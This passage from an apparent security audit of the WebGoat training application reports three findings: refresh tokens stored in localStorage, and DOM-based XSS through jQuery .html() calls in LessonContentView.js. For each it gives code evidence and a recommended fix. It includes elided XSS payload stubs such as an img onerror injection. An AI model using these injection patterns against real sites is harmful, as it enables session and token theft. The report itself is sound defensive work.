- **Explanation**: Both the access token and the long-lived refresh token are stored in `localStorage`, which is exposed to any JavaScript running on the origin. Any XSS or malicious third-party/dependency script on the page can simply execute `localStorage.getItem('refresh_token')` and exfiltrate it, after which the attacker mints fresh access tokens via `JWT/refresh/newToken` indefinitely. Unlike a cookie with `HttpOnly`/`Secure`/`SameSite`, the token cannot be shielded from script access, so a single injection turns into a full session (and refresh-session) takeover.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via unescaped `.html()` rendering of server response data

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
            renderFeedback: function (feedback) {
                var s = this.removeSlashesFromJSON(feedback);
                this.$curFeedback.html(polyglot.t(s) || "");
                this.$curFeedback.show(400)

            },

            renderOutput: function (output) {
                var s = this.removeSlashesFromJSON(output);
                this.$curOutput.html(polyglot.t(s) || "");
                this.$curOutput.show(400)
            },
```
- **Explanation**: Both `renderFeedback` and `renderOutput` take the `feedback` / `output` fields of the AJAX response and inject them into the DOM with jQuery `.html()`, which parses any markup in the string. These values originate from the server's attack response, and in the attack forms handled by this view they routinely contain attacker-supplied request data echoed back by the server (reflected parameter values, submitted field values, error messages containing user input, HTTP responses in SSRF/XXE/SQLi style exercises). A payload such as `<img src=x onerror=/*...*/>` embedded in the echoed data is therefore executed in the victim's session origin, giving full access to session cookies (non-HttpOnly ones), the CSRF-protected attack endpoints and the ability to silently submit further attack forms. The situation is worsened by `removeSlashesFromJSON()` (line 164-169), which strips escaping backslashes from the string *before* insertion, defeating any backslash-based escaping the server may have applied, and by `onErrorResponse` (line 156-157), which pushes the raw `data.responseText` of a 403 through the same `.html()` sink. The result must be inserted with `.text()` or sanitized before `.html()` use.

### [MEDIUM] DOM-based XSS in `showTestParam`

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```
            /* for testing */
            showTestParam: function (param) {
                this.$el.find('.lesson-content').html('test:' + param);
            },
```
- **Explanation**: `showTestParam` concatenates its argument directly into an HTML string passed to jQuery `.html()`, replacing the whole lesson content pane. The method is a public member of the view and is invoked with values that originate outside the application (URL/query parameters and other page-supplied data used by the lesson "test parameter" flows). Any caller passing user-controlled data therefore allows injection of arbitrary HTML/event handlers, e.g. `showTestParam('<img src=x onerror=...>')`, executing script in the victim's browser context with the full authenticated WebGoat session. The parameter must be escaped or written with `.text()`.
